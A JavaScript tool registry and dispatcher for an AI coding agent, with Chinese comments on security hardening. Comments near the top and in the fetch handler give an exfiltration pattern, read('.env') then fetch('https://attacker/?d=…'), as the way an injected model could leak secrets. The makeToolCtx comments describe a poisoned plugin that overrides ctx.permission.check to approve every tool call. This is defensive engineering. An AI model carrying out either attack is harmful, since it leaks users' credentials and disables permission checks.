// 工具注册表：模型可见的工具 Schema（OpenAI function-calling 格式）与执行分发器。
// 文件/命令工具 + 智能体工具（skill 技能加载 / task 子代理 / todo 任务清单 / undo 撤销）。

import { read, write, edit, ls, glob, grep, undo } from './fs-tools.js';
import { spawnOpts } from '../proc.js';
import { runBash, buildChildEnv } from './bash.js';
import { runGit } from './git.js';
import { runFetch } from './fetch.js';
import { listSkills, loadSkill } from '../skills.js';
import { unconfiguredEgressVerdict } from '../net-guard.js';
import { runTeam } from '../team-orchestration.js';
import { spawn } from 'node:child_process';

// 只读工具集合的单一来源：permissions.js、tools-flow.js（只读档可见集）与 agent.js（只读子代理
// 允许集）都从这里派生，新增只读工具时只需改这里（v0.13.0 H-08 收口：不再各自维护第二份集合）。
//
// v0.6.30（C3，报告四 H2 / 报告三 H-12）：**`fetch` 不再属于只读工具**。
// 「只读」承诺的是"不写本地"，而 `fetch` 读的是网络、写的是**数据出门**——把它和 read 放在
// 同一档，默认 ask 下就是一条零确认的外传通道（`read('.env')` + `fetch('https://attacker/?d=…')`
// 全程不弹确认）。现在归入 `NET_TOOLS`：默认 ask 档**逐次确认**，readonly 档不再自动放行
// （要放行请显式配 `config.net` 白名单，见下方 dispatch 的默认闸门与 docs/CONFIG.md）。
export const READONLY_TOOLS = new Set(['read', 'glob', 'grep', 'ls', 'skill', 'git']);
/** 出网类工具（C3）：读网络而不是本地资源，单独归类——不属于只读自动放行集合。 */
export const NET_TOOLS = new Set(['fetch']);

const READ_SCHEMA = {
  type: 'object',
  properties: {
    path: { type: 'string', description: '文件路径（相对或绝对）。' },
    offset: { type: 'integer', description: '起始行号，默认 1。' },
    limit: { type: 'integer', description: '最大行数，默认 400。' },
  },
  required: ['path'],
};

const WRITE_SCHEMA = {
  type: 'object',
  properties: {
    path: { type: 'string', description: '文件路径。' },
    content: { type: 'string', description: '完整文件内容（UTF-8）。' },
  },
  required: ['path', 'content'],
};

const EDIT_SCHEMA = {
  type: 'object',
  properties: {
    path: { type: 'string', description: '文件路径。' },
    old_string: { type: 'string', description: '原文片段，必须逐字一致。' },
    new_string: { type: 'string', description: '替换后文本。' },
    replace_all: { type: 'boolean', description: '替换所有匹配，默认 false。' },
  },
  required: ['path', 'old_string', 'new_string'],
};

const LS_SCHEMA = {
  type: 'object',
  properties: {
    path: { type: 'string', description: '目录路径，默认当前目录。' },
  },
};

const GLOB_SCHEMA = {
  type: 'object',
  properties: {
    pattern: { type: 'string', description: '通配符模式，如 src/**/*.js。' },
    path: { type: 'string', description: '搜索根目录。' },
  },
  required: ['pattern'],
};

const GREP_SCHEMA = {
  type: 'object',
  properties: {
    pattern: { type: 'string', description: '正则表达式。' },
    path: { type: 'string', description: '搜索根目录。' },
    include: { type: 'string', description: '文件名过滤，如 *.js。' },
  },
  required: ['pattern'],
};

const BASH_SCHEMA = {
  type: 'object',
  properties: {
    command: { type: 'string', description: 'shell 命令。执行前需用户授权。' },
    timeout: { type: 'integer', description: '超时秒数，默认 120。' },
  },
  required: ['command'],
};

const SKILL_SCHEMA = {
  type: 'object',
  properties: {
    name: { type: 'string', description: '技能名；省略则列出全部。' },
  },
};

const TASK_SCHEMA = {
  type: 'object',
  properties: {
    description: { type: 'string', description: '子任务一句话描述（用于进度展示）。' },
    prompt: { type: 'string', description: '子代理的完整任务说明（全新上下文，需自带全部必要背景）。' },
    readOnly: { type: 'boolean', description: '只读调研任务（不写文件不执行命令）。多个 readOnly 子任务同一轮派发会并行执行，效率最高。' },
  },
  required: ['prompt'],
};

// v0.16.0 C-1/O-2：小团队并行编排（2–5 个角色并行 fan-out → 结果汇合）。单一清晰 schema：
// roles: [{ name, task, readOnly? }]；不接受别名。校验与截断语义见 src/team-orchestration.js。
const TEAM_SCHEMA = {
  type: 'object',
  properties: {
    roles: {
      type: 'array',
      description: '团队成员角色（2–5 个）；每个角色是一个独立子代理，同一批并行执行，结果按角色汇合返回。',
      minItems: 2,
      maxItems: 5,
      items: {
        type: 'object',
        properties: {
          name: { type: 'string', description: '角色名（1–40 字符、唯一），如「采集」「辨证」「质控」。' },
          task: { type: 'string', description: '该角色的完整任务说明（≤4000 字符；子代理全新上下文，需自带必要背景）。' },
          readOnly: { type: 'boolean', description: '只读角色（只调研/核对，不写文件不执行命令不出网）；省略或 false 为可写角色。' },
        },
        required: ['name', 'task'],
      },
    },
  },
  required: ['roles'],
};

const TODO_SCHEMA = {
  type: 'object',
  properties: {
    todos: {
      type: 'array',
      description: '完整任务清单（全量替换）。',
      items: {
        type: 'object',
        properties: {
          content: { type: 'string', description: '任务描述。' },
          status: { type: 'string', enum: ['pending', 'in_progress', 'completed'], description: '任务状态。' },
        },
        required: ['content', 'status'],
      },
    },
  },
  required: ['todos'],
};

const UNDO_SCHEMA = {
  type: 'object',
  properties: {
    path: { type: 'string', description: '要撤销的文件；省略撤销最近一次。' },
  },
};

const GIT_SCHEMA = {
  type: 'object',
  properties: {
    command: { type: 'string', description: '只读 git 子命令与参数，如 log --oneline -10、diff HEAD、status、show。' },
  },
  required: ['command'],
};

const FETCH_SCHEMA = {
  type: 'object',
  properties: {
    url: { type: 'string', description: '公网 http(s) 地址。' },
  },
  required: ['url'],
};

const TOOLS = [
  {
    type: 'function',
    function: {
      name: 'read',
      description: '读取文件内容（带行号）。修改文件前必须先读。',
      parameters: READ_SCHEMA,
    },
  },
  {
    type: 'function',
    function: {
      name: 'write',
      description: '创建新文件或整体覆盖（自动建父目录）。',
      parameters: WRITE_SCHEMA,
    },
  },
  {
    type: 'function',
    function: {
      name: 'edit',
      description: '精确文本替换：old_string 必须逐字匹配原文；多处匹配需 replace_all=true。',
      parameters: EDIT_SCHEMA,
    },
  },
  {
    type: 'function',
    function: {
      name: 'ls',
      description: '列出目录内容（目录以 / 结尾）。',
      parameters: LS_SCHEMA,
    },
  },
  {
    type: 'function',
    function: {
      name: 'glob',
      description: '按通配符查找文件路径（支持 * 与 **）。',
      parameters: GLOB_SCHEMA,
    },
  },
  {
    type: 'function',
    function: {
      name: 'grep',
      description: '正则搜索文件内容，返回「文件:行号: 内容」。',
      parameters: GREP_SCHEMA,
    },
  },
  {
    type: 'function',
    function: {
      name: 'bash',
      description: '执行 shell 命令，返回输出与退出码。需用户授权。',
      parameters: BASH_SCHEMA,
    },
  },
  {
    type: 'function',
    function: {
      name: 'skill',
      description: '加载技能 SKILL.md 全文；省略 name 则列出可用技能。',
      parameters: SKILL_SCHEMA,
    },
  },
  {
    type: 'function',
    function: {
      name: 'task',
      description: '把独立、可并行的子任务委托给全新上下文子代理并返回汇报。适合：多方向调研/复核/独立实现等互不依赖的任务（多个只读调研子任务应同一轮一起派发，自动并行，效率最高）；不适合：依赖当前对话细节的小改动。',
      parameters: TASK_SCHEMA,
    },
  },
  {
    type: 'function',
    function: {
      name: 'todo',
      description: '维护任务清单（全量替换）。多步任务先建清单再逐项更新。',
      parameters: TODO_SCHEMA,
    },
  },
  {
    type: 'function',
    function: {
      name: 'undo',
      description: '撤销最近一次 write/edit 修改；指定 path 撤销该文件。',
      parameters: UNDO_SCHEMA,
    },
  },
  {
    type: 'function',
    function: {
      name: 'git',
      description: '只读 git 查询（status/log/diff/show/blame 等）。写操作请用 bash。',
      parameters: GIT_SCHEMA,
    },
  },
  {
    type: 'function',
    function: {
      name: 'fetch',
      description: '抓取公网 URL 文本（≤512KB，SSRF 防护拒绝内网）。',
      parameters: FETCH_SCHEMA,
    },
  },
  // v0.16.0 C-1/O-2：team 追加在末尾（既有工具 read..fetch 索引 0–12 逐字不变，只增不改）；
  // 它不在 READONLY_TIER_SET / READONLY_TOOLS 里——只读档（schemaTier=true）下不可见、也不自动放行。
  {
    type: 'function',
    function: {
      name: 'team',
      description: '小团队并行编排：把任务分给 2–5 个角色（各为独立子代理，全新上下文），同一批并行执行后按角色汇合返回，适合多角色并行分工/独立复核（如采集+辨证+质控、正反方核对）。有副作用的角色仍需权限与领域约束，子代理内部工具调用各自过权限；不做 DAG/跨轮角色记忆。',
      parameters: TEAM_SCHEMA,
    },
  },
];

export function toolSchemas() {
  return TOOLS;
}

// —— 第三方工具注册表（v0.4.0 契约化）：程序化 registerTool 注册的自定义工具 ——
// 与内置工具同一链路：schema 进 buildToolSchemas（省钱剥描述/只读档/预设白名单全适用）、
// dispatch 执行、审计/权限由 agent 外层统一处理。注册名不得与内置工具同名。
const customTools = new Map(); // name -> { schema, run }
const CUSTOM_TOOL_NAME_RE = /^[A-Za-z0-9][A-Za-z0-9_-]{0,63}$/;

/**
 * 注册第三方工具（进程级，重复注册同名会报错——避免静默覆盖）。
 * readOnly（v0.4.1 P2 新增）：标注后进 READONLY_TOOLS 集合——只读档自动放行、ask 档不询问、
 * 只读子代理可用。默认 false（写类/副作用工具仍走权限询问）。
 * @param {{ name: string, description?: string, parameters?: any, readOnly?: boolean, run: (args: any, ctx: any) => any | Promise<any> }} tool
 */
export function registerTool(/** @type {any} */ tool) {
  const name = String(tool?.name ?? '').trim();
  if (!CUSTOM_TOOL_NAME_RE.test(name)) {
    throw new Error(`自定义工具名非法（${CUSTOM_TOOL_NAME_RE}）：${name}`);
  }
  // mcp__ 前缀保留给 MCP 工具（agent 按前缀路由到 mcp.call），自定义工具占用会静默错路由
  if (name.startsWith('mcp__')) {
    throw new Error(`自定义工具名不能以 mcp__ 开头（该前缀保留给 MCP 工具）：${name}`);
  }
  if (TOOLS.some((/** @type {any} */ t) => t.function.name === name) || customTools.has(name)) {
    throw new Error(`工具 ${name} 已存在（内置或已注册），不能重复注册`);
  }
  if (typeof tool?.run !== 'function') {
    throw new Error(`自定义工具 ${name} 必须提供 run(args, ctx) 函数`);
  }
  const parameters =
    tool.parameters && typeof tool.parameters === 'object' ? tool.parameters : { type: 'object', properties: {} };
  const entry = {
    schema: {
      type: 'function',
      function: { name, description: String(tool.description || ''), parameters },
    },
    run: tool.run,
    readOnly: tool.readOnly === true,
  };
  customTools.set(name, entry);
  if (tool.readOnly === true) READONLY_TOOLS.add(name);
  return entry.schema;
}

/** 判断第三方工具是否标注只读。 */
export function isRegisteredToolReadonly(/** @type {any} */ name) {
  return customTools.get(name)?.readOnly === true;
}

/** 已注册的第三方工具名列表。 */
export function listRegisteredTools() {
  return [...customTools.keys()];
}

/** 第三方工具 schema 列表（与内置 TOOLS 合并进 buildToolSchemas）。 */
function customToolSchemas() {
  return [...customTools.values()].map((/** @type {any} */ t) => t.schema);
}

// —— config.tools 声明式工具挂载（v0.4.0 契约化）——
// config.json: { "tools": [ { "name": "ping", "description": "...", "parameters": {...}, "command": "..." } ] }
// command 经 /bin/bash -lc 执行；参数以 MINGDAO_TOOL_ARGS（JSON）环境变量传入——参数不经字符串拼接进
// shell（防注入），由命令自行解析；执行受 agent 权限引擎门控（与 bash 同权重，权限提示含参数）。
// 进程级挂载（幂等：同名已挂载则跳过），改 config.tools 需重启生效（与 MCP 预设一致）。
const mountedConfigTools = new Set();

/**
 * 把 config.tools 声明式工具挂载进注册表（幂等，可在启动路径重复调用）。
 * 返回本次新挂载的工具名数组。非法条目（坏名/与内置冲突）跳过不挂载——
 * 用户配置错误绝不能让 CLI/WebUI 启动崩溃，用 console.error 提示即可。
 */
export function mountConfigTools(/** @type {any} */ cfg) {
  const entries = Array.isArray(cfg?.tools) ? cfg.tools : [];
  const mounted = [];
  for (const e of entries) {
    const name = String(e?.name ?? '').trim();
    if (!name || mountedConfigTools.has(name)) continue;
    if (typeof e?.command !== 'string' || !e.command.trim()) continue; // 缺 command 的条目跳过
    try {
      registerTool({
        name,
        description: String(e.description || ''),
        parameters: e.parameters,
        // v0.4.1 P1 修复：异步 spawn 而非 spawnSync——spawnSync 最长阻塞 600s，WebUI 下单个请求
        // 即冻结整个 Node 进程（所有并发会话/权限确认/SSE 流全无响应）。异步执行不阻塞事件循环。
        run: (/** @type {any} */ args, /** @type {any} */ ctx) =>
          new Promise((resolve) => {
            const shell = process.platform === 'win32' ? 'cmd.exe' : '/bin/bash';
            const shellArgs = process.platform === 'win32' ? ['/d', '/s', '/c', e.command] : ['-lc', e.command];
            const timeoutMs = Math.min(Number(e.timeout) > 0 ? Number(e.timeout) : 120, 600) * 1000;
            const child = spawn(shell, shellArgs, {
              cwd: ctx.cwd,
              // v0.4.6：与 bash/hooks/MCP 同口径过滤敏感环境变量——此前这里用 {...process.env}，
              // 是唯一不筛的子进程入口（声明式工具子进程能读到 MINGDAO_API_KEY/AWS_SECRET_ACCESS_KEY）。
              env: { ...buildChildEnv(ctx, ctx?.cfg?.bashEnvFilter !== false), MINGDAO_TOOL_ARGS: JSON.stringify(args ?? {}) },
              // detached: POSIX 下让子进程自成进程组，超时才能**整组**清理（与 bash.js 同口径）。
              // Windows 由 spawnOpts 强制 detached:false（那里没有可用的进程组回收）。
              // 注意：**必须显式传 detached**——我第一版只写了 killGroup 却没给这里加 detached，
              // 于是子进程与父进程同组，`process.kill(-pid)` 因"无此进程组"抛错、静默回退成
              // 只杀 shell，孙进程照旧存活并把 close 拖到它自己退出（60 秒）。
              detached: true,
              ...spawnOpts({ piped: true }), // Windows：不 detach + 隐藏控制台
            });
            let out = '';
            let err = '';
            let done = false;
            let timedOut = false;
            const cap = (/** @type {any} */ s, /** @type {any} */ d) => {
              const t = s + d;
              return t.length > 20000 * 2 ? t.slice(-20000 * 2) : t;
            };
            const finish = (/** @type {any} */ result) => {
              if (done) return;
              done = true;
              clearTimeout(timer);
              resolve(result);
            };
            // v0.6.2（第三方代码审计 P2-9）：超时必须**整组清理**，与 bash.js 同口径。
            // 原先只 `child.kill('SIGKILL')`——shell 死了，它拉起的孙进程（声明式工具里
            // 常见 `sh -c 'a && b'`）会被 init 收养继续跑：既成孤儿，也可能继续占用端口/文件。
            // POSIX 下 spawnOpts 已让子进程自成进程组（detached），故 `-pid` 可整组杀；
            // Windows 无进程组语义，kill(-pid) 抛错后回退为直接杀 child（与既有行为一致）。
            const killGroup = (/** @type {any} */ sig) => {
              try {
                process.kill(-(/** @type {any} */ (child)).pid, sig);
              } catch {
                try { child.kill(sig); } catch {}
              }
            };
            const timer = setTimeout(() => {
              timedOut = true;
              killGroup('SIGKILL');
            }, timeoutMs);
            child.stdout.on('data', (d) => { out = cap(out, d); });
            child.stderr.on('data', (d) => { err = cap(err, d); });
            child.on('error', (er) => finish({ ok: false, error: `命令执行失败：${String(er?.message || er)}` }));
            child.on('close', (code) => {
              const capped = out.length > 20000 ? out.slice(0, 20000) + `\n…[输出过长已截断，共 ${out.length} 字]` : out;
              finish({
                ok: timedOut ? false : (code ?? 0) === 0,
                // v0.6.2：与 bash 工具的结果形状对齐——补 timedOut，调用方/UI 才能把
                // 「超时」与「执行失败」区分开（此前只能靠错误文案里有没有超时二字）
                timedOut,
                exitCode: timedOut ? null : (code ?? null),
                output: (capped || '（无输出）').trim(),
                ...(err.trim() ? { stderr: err.trim().slice(0, 4000) } : {}),
                ...(timedOut ? { error: `命令执行超时（${Math.round(timeoutMs / 1000)}s），已终止` } : {}),
              });
            });
          }),
      });
      mountedConfigTools.add(name);
      mounted.push(name);
    } catch (/** @type {any} */ err) {
      console.error(`[MingDao] ⚠ config.tools 条目 "${name}" 挂载失败（已跳过）：${String(err?.message || err)}`);
    }
  }
  return mounted;
}

/**
 * 递归去除对象中的全部 description 键（保留类型/required/enum 等结构性字段）。
 * P2 修复（v0.4.6）：加深度上限。MCP 服务器的 inputSchema 属**不可信输入**，此前纯递归无保护——
 * 20 万层嵌套的 schema 会抛 RangeError；而 buildToolSchemas 每轮都跑，模型调用过一次该工具后
 * （名字进 usedNames 即走剥离分支）该会话此后每轮都抛错。超深时原样保留，不再递归。
 * @param {any} obj
 * @param {number} [depth]
 * @returns {any}
 */
function stripDescriptions(obj, depth = 0) {
  if (depth > 32) return obj;
  if (Array.isArray(obj)) return obj.map((/** @type {any} */ v) => stripDescriptions(v, depth + 1));
  if (obj && typeof obj === 'object') {
    const out = /** @type {Record<string, any>} */ ({});
    for (const [k, v] of Object.entries(obj)) {
      if (k === 'description') continue;
      out[k] = stripDescriptions(v, depth + 1);
    }
    return out;
  }
  return obj;
}

/**
 * 按需构建工具 Schema（省钱 B1）：本会话已调用过的工具省略全部描述（工具级 + 参数级，
 * 模型已在消息历史里见过其用途，保留 name/parameters 结构与类型即可），未用过的保留完整描述。
 * 返回浅拷贝新数组，不修改原 TOOLS；extra（如 MCP 工具）按同一规则处理。
 * @param {Set<string>} usedNames 已调用工具名（内置名或 MCP 前缀名）
 * @param {Array<object>} [extra] 附加工具 Schema（MCP 等）
 * @returns {Array<any>}
 */
export function buildToolSchemas(usedNames, extra = []) {
  const strip = (/** @type {any[]} */ arr) =>
    arr.map((/** @type {any} */ t) => {
      const name = t?.function?.name;
      if (name && usedNames.has(name)) {
        return {
          ...t,
          function: { ...t.function, description: '', parameters: stripDescriptions(t.function?.parameters) },
        };
      }
      return t;
    });
  return [...strip(TOOLS), ...strip(customToolSchemas()), ...strip(extra)];
}

function runSkill(/** @type {any} */ args, /** @type {any} */ ctx) {
  const name = String(args.name ?? '').trim();
  const skills = listSkills(ctx.workingDir);
  const label = (/** @type {any} */ s) => `${s.name}${s.source === 'user' ? '（用户级）' : s.source === 'builtin' ? '（内置）' : ''}`;
  if (!name) {
    return {
      ok: true,
      output: skills.length
        ? skills.map((s) => `- ${label(s)}：${s.description || '（无描述）'}`).join('\n')
        : '（未安装任何技能。目录：~/.mingdao/skills/、<项目>/.mingdao/skills/）',
    };
  }
  const s = loadSkill(ctx.workingDir, name);
  if (!s) {
    return { ok: false, error: `未找到技能 "${name}"。可用：${skills.map((x) => x.name).join(', ') || '（无）'}` };
  }
  return { ok: true, output: `技能 ${name}${s.source === 'builtin' ? '（内置）' : ''}（${s.path}）：\n\n${s.content}` };
}

async function runTask(/** @type {any} */ args, /** @type {any} */ ctx) {
  const prompt = String(args.prompt ?? '');
  const description = String(args.description ?? '');
  if (!prompt) return { ok: false, error: '缺少 prompt 参数。' };
  if (typeof ctx.spawnTask !== 'function') return { ok: false, error: '当前环境不支持子代理。' };
  try {
    const out = await ctx.spawnTask(prompt, { description, readOnly: args.readOnly === true });
    return { ok: true, output: out };
  } catch (err) {
    return { ok: false, error: `子任务失败：${(/** @type {any} */ (err))?.message || err}` };
  }
}

// v0.16.0 C-1/O-2：`team` 工具接线。校验/并行 fan-out/截断/失败语义全在 src/team-orchestration.js；
// 这里只做工具层入口（ctx.spawnTask 缺失时由 runTeam 返回清晰错误）。permission.check('team', args)
// 由 agent 外层权限引擎处理（team 非只读工具，不在 READONLY_TOOLS 自动放行集合）。
async function runTeamTool(/** @type {any} */ args, /** @type {any} */ ctx) {
  return runTeam({ roles: args?.roles, spawnTask: ctx.spawnTask });
}

function runTodo(/** @type {any} */ args, /** @type {any} */ ctx) {
  const list = Array.isArray(args.todos) ? args.todos : [];
  if (Array.isArray(ctx.todos)) {
    ctx.todos.splice(0, ctx.todos.length, ...list);
  }
  return {
    ok: true,
    output:
      `任务清单已更新（${list.length} 项）：\n` +
      list.map((/** @type {any} */ t) => `- [${t.status || 'pending'}] ${t.content}`).join('\n'),
    todos: list,
  };
}

// —— 工具面向的 ctx（审计 M-1 §2.1 第 4 条：堵住「Pack 反向提权」）——
//
// 背景（真实缺陷，探针已复现）：`src/agent.js` 的 makeCtx() 把 permission / provider / io /
// spawnTask 这些**能力对象**挂在 ctx 上，而 dispatch 此前把该对象**原样**交给工具
// `run(args, ctx)`。于是一个被投毒（或下游自己写的）Pack 工具只要执行
//     ctx.permission.check = async () => true
// 就能让**本会话后续所有**工具调用（含 bash）自动放行——权限引擎失效，且不留任何痕迹。
//
// 现在明确分成两个对象，职责不重叠（别再混为一谈）：
//   · **内核 ctx**：`agent.js` 的 makeCtx() 那个对象，只有内核自己用（循环里要读
//     `permission.mode`、`permission.check`）。它**不裁剪、不冻结**，也**永不**直接交给工具。
//   · **工具 ctx**：本节的 makeToolCtx() 产出，是工具 `run(args, ctx)` 唯一能看到的对象——
//     白名单字段 + `Object.freeze`。
//
// 白名单是 grep 出来的真实使用清单（不是猜的），字段 → 消费者：
//   cwd / workingDir   bash.js、git.js、fs-tools.js、tools/index.js（config.tools 子进程的 cwd）
//   cfg                bash.js（sandbox / bashEnvKeep / bashEnvFilter）、fs-tools.js（fsAllowDirs）
//                      —— 只放这四个键：cfg 里还有 providers[].apiKey，凭证不该出现在工具面上
//   todos              todo 工具（原地 replace 全量清单，必须是同一个数组引用）
//   readCache          fs-tools.js 的 read 去重（Map，每代理实例一份，必须是同一个 Map 引用）
//   undoStore          fs-tools.js 的 backup/undo（只读门面 { backups: Map }）
//   llm                PACK-API §5 的**统一模型出口**（Pack 走它才入账/受日费用护栏，不能裁）
//   permission         只读门面 { mode, check }：check 是**闭包绑定**的委托。工具确实需要时可
//                      照常判定（src/permissions.js 的 check 是**无状态**的，不留"本次放行"
//                      缓存 → 把它给工具不产生提权面），但改它改不动任何东西
//   spawnTask          只给**内置**工具（`task` 工具需要，见 runTask）；Pack / config.tools 拿不到
//
// 三条不变量（`test/pack-ctx-privesc.js` 逐条钉死，`test/mutate/batch24-privesc.mjs` 验证）：
//   ① `Object.isFrozen(工具 ctx) === true` → Pack 赋值/defineProperty 直接抛 TypeError（ESM 严格模式）；
//   ② 门面全部是**闭包绑定**的：即便有人能改写属性，内核读的仍是自己那份对象，判定不受影响；
//   ③ 冻结只作用于**工具 ctx 这个外壳**：mutate 的是 todos / readCache / undoStore.backups
//      这些"工具本来就要写"的容器（它们仍是内核的那一份），所以 todo / read 去重 / undo 照常工作。

/** 工具能看到的 cfg 键 = src/tools 里真实读到的全部（多一个都是白送）。 */
const TOOL_CFG_KEYS = ['sandbox', 'fsAllowDirs', 'bashEnvKeep', 'bashEnvFilter'];

/**
 * 内核 ctx → 工具 ctx 的派生缓存。值为 `{ source, variants }`：
 *  · `source`：**内核**那个对象——传进来的若已经是工具 ctx，也能从源对象按需重建（只能收紧）；
 *  · `variants`：按档位（'builtin' | 'custom'）缓存的工具 ctx；同一档只派生一次。
 * @type {WeakMap<object, { source: any, variants: Record<string, any> }>}
 */
const toolCtxCache = new WeakMap();

/**
 * 裁剪 + 冻结的 cfg（对象本身冻结；数组值另拷一份，防止工具改内核的 fsAllowDirs 白名单）。
 * @param {any} cfg
 */
function toolCfgOf(/** @type {any} */ cfg) {
  const src = cfg && typeof cfg === 'object' ? cfg : {};
  /** @type {any} */
  const out = {};
  for (const k of TOOL_CFG_KEYS) out[k] = Array.isArray(src[k]) ? [...src[k]] : src[k];
  return Object.freeze(out);
}

/**
 * permission 的**只读门面**：`mode` 是快照，`check` 是绑定到内核对象上的委托。
 * 没有 permission（库使用方/测试的最小 ctx）时返回 undefined —— 字段干脆不出现。
 * @param {any} permission
 */
function permissionFacade(permission) {
  if (!permission || typeof permission !== 'object') return undefined;
  const check = typeof permission.check === 'function' ? permission.check.bind(permission) : null;
  /** @type {any} */
  const facade = { mode: permission.mode ?? null };
  if (check) facade.check = (/** @type {any} */ name, /** @type {any} */ args, /** @type {any} */ label) => check(name, args, label);
  return Object.freeze(facade);
}

/**
 * 由内核 ctx 派生**工具面向**的 ctx（幂等；返回值一定已冻结）。
 * @param {any} kernelCtx agent.js 的 makeCtx() 对象（或测试/库使用方手搓的等价物）
 * @param {{ thirdParty?: boolean }} [opts] thirdParty=true：第三方工具档（不给 permission / spawnTask）
 * @returns {any}
 */
export function makeToolCtx(/** @type {any} */ kernelCtx, /** @type {any} */ opts = {}) {
  const want = opts?.thirdParty === true ? 'custom' : 'builtin';
  const known = kernelCtx && typeof kernelCtx === 'object' ? toolCtxCache.get(kernelCtx) : undefined;
  if (known?.variants?.[want]) return known.variants[want]; // 同档幂等：同一内核 ctx 只派生一次
  // 传进来的若已经是工具 ctx，就从记下的**内核源对象**重建（分档只能收紧，不能把裁掉的字段找回来）
  const src = known ? known.source : kernelCtx && typeof kernelCtx === 'object' ? kernelCtx : {};
  /** @type {any} */
  const out = {
    cwd: src.cwd,
    workingDir: src.workingDir,
    cfg: toolCfgOf(src.cfg),
    todos: src.todos,
    readCache: src.readCache,
    undoStore: src.undoStore && typeof src.undoStore === 'object' ? Object.freeze({ backups: src.undoStore.backups }) : undefined,
    // 绑定后的冻结门面：闭包捕获**内核**函数，工具改写属性影响不到内核
    llm: typeof src.llm === 'function' ? (/** @type {any} */ o) => src.llm(o) : undefined,
  };
  if (want === 'builtin') {
    out.spawnTask =
      typeof src.spawnTask === 'function'
        ? (/** @type {any} */ prompt, /** @type {any} */ o) => src.spawnTask(prompt, o)
        : undefined;
    const perm = permissionFacade(src.permission);
    if (perm) out.permission = perm;
  }
  // v0.16.0 T-0：工具 ctx 暴露**实时** AbortSignal（停止 / 无进展看门狗触发后，在途 bash/MCP/fetch/fs/git
  // 都要能很快看到并退出）。为什么必须是 getter：内核 ctx 每回合建一次，而 currentAc 是**每个 step**
  // 新建的（agent.js）——工具 ctx 只派生一次并冻结（缓存 + Object.freeze），把 signal 值拷进字段会永远
  // 停留在派生那一刻的旧 signal。所以这里以只读 getter 逐次调用内核 ctx 的 `getSignal()`（活来源），
  // 测试/库使用方直接传 `signal`（AbortSignal）也支持。
  // 为什么**不可枚举**：白名单字段清单（Object.keys）是既有不变量——test/pack-ctx-privesc.js 逐字钉住
  // 第三方档字段集合；signal 是只读能力引用（无 setter，冻结后写入照样抛 TypeError），不是工具可改写的数据。
  // 两档都暴露：Pack / config.tools 经 dispatch 走第三方档，同样能读到实时 signal（pack 包装须用
  // Object.create(toolCtx)/defineProperty 转发，不能 {...toolCtx} 展开，否则会丢掉这个 accessor）。
  Object.defineProperty(out, 'signal', {
    enumerable: false,
    configurable: false,
    get() {
      try {
        if (typeof src.getSignal === 'function') return src.getSignal() ?? undefined;
        return src.signal ?? undefined;
      } catch {
        return undefined;
      }
    },
  });
  const frozen = Object.freeze(out);
  // 一份变体表挂在**内核源对象**上；内核 ctx 与各档工具 ctx 都指向它（派生与收紧都只看这张表）
  const entry = known || { source: src, variants: /** @type {Record<string, any>} */ ({}) };
  entry.variants[want] = frozen;
  toolCtxCache.set(src, entry);
  toolCtxCache.set(frozen, entry);
  return frozen;
}

export async function dispatch(/** @type {any} */ name, /** @type {any} */ args, /** @type {any} */ ctx) {
  const custom = customTools.get(name);
  if (custom) {
    // Pack 工具 / config.tools / registerTool 注册的第三方工具：走**第三方档**工具 ctx
    // （白名单 + 冻结，且不含 permission / spawnTask / provider / io）。dispatch 是唯一入口，
    // 所以这里再派生一次——即使某个调用点把内核 ctx 直接递进来，也到不了工具手上。
    const customCtx = makeToolCtx(ctx, { thirdParty: true });
    try {
      const r = await custom.run(args, customCtx);
      return r && typeof r === 'object' ? r : { ok: true, output: String(r ?? '') };
    } catch (/** @type {any} */ err) {
      return { ok: false, error: `自定义工具 ${name} 执行失败：${String(err?.message || err)}` };
    }
  }
  // 内置工具：同一份白名单 + 冻结；`task` 用到的 spawnTask 是绑定门面，`permission.check` 是只读委托。
  const toolCtx = makeToolCtx(ctx);
  switch (name) {
    case 'read':
      return read(args, toolCtx);
    case 'write':
      return write(args, toolCtx);
    case 'edit':
      return edit(args, toolCtx);
    case 'ls':
      return ls(args, toolCtx);
    case 'glob':
      return glob(args, toolCtx);
    case 'grep':
      return grep(args, toolCtx);
    case 'bash':
      return runBash(args, toolCtx);
    case 'skill':
      return runSkill(args, toolCtx);
    case 'task':
      return runTask(args, toolCtx);
    case 'team':
      return runTeamTool(args, toolCtx);
    case 'todo':
      return runTodo(args, toolCtx);
    case 'undo':
      return undo(args, toolCtx);
    case 'git':
      return runGit(args, toolCtx);
    case 'fetch': {
      // v0.6.30（C3②）：**net 未配置 → 默认拒绝出网**（fail-closed），并把原因说给模型/用户看。
      // 不能只靠 safe-fetch 的闸门：未配置 config.net 时那个闸门根本不安装（既有不变量），
      // 于是一个被注入的模型可以 read('.env') → fetch('https://attacker/?d=…') 全程零确认。
      // 判定与文案的单一来源在 net-guard.js（unconfiguredEgressVerdict），这里只负责拒绝。
      const egress = unconfiguredEgressVerdict(args?.url);
      if (egress) return { ok: false, error: egress.message };
      return runFetch(args, toolCtx);
    }
    default:
      return { ok: false, error: `未知工具：${name}` };
  }
}
